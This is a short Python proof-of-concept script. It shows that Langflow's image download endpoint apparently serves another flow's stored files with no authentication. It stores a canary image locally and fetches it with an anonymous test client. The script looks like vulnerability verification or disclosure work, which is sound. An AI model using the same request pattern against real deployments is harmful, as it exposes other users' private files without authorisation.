"""Read another flow's stored image without authentication.

`download_image` takes flow_id/file_name from the URL, has no auth dependency,
and passes them straight to the storage service. This builds a mini app from
the real router, stores a canary in flow A, then reads it with an anonymous
client.
"""
import uuid
from pathlib import Path
from types import SimpleNamespace

from fastapi import FastAPI
from fastapi.testclient import TestClient

from langflow.api.v1 import files
from langflow.services.deps import get_storage_service
from langflow.services.storage.local import LocalStorageService


class SettingsService:
    settings = SimpleNamespace(config_dir="/tmp/langflow_poc_images")


def main() -> None:
    root = Path("/tmp/langflow_poc_images")
    flow_id = uuid.uuid4()
    (root / str(flow_id)).mkdir(parents=True, exist_ok=True)
    (root / str(flow_id) / "secret.png").write_bytes(b"CANARY-IMAGE-CONTENT")

    service = LocalStorageService(SimpleNamespace(), SettingsService())
    files.get_storage_service = lambda: service  # type: ignore[assignment]

    app = FastAPI()
    app.include_router(files.router, prefix="/api/v1")
    app.dependency_overrides[get_storage_service] = lambda: service

    client = TestClient(app)
    r = client.get(f"/api/v1/files/images/{flow_id}/secret.png")

    if r.status_code == 200 and b"CANARY-IMAGE-CONTENT" in r.content:
        print("VULNERABLE: anonymous client read a flow image")
        print("  status:", r.status_code, "body:", r.content[:40])
    else:
        print("NOT VULNERABLE:", r.status_code, r.text[:120])


if __name__ == "__main__":
    main()
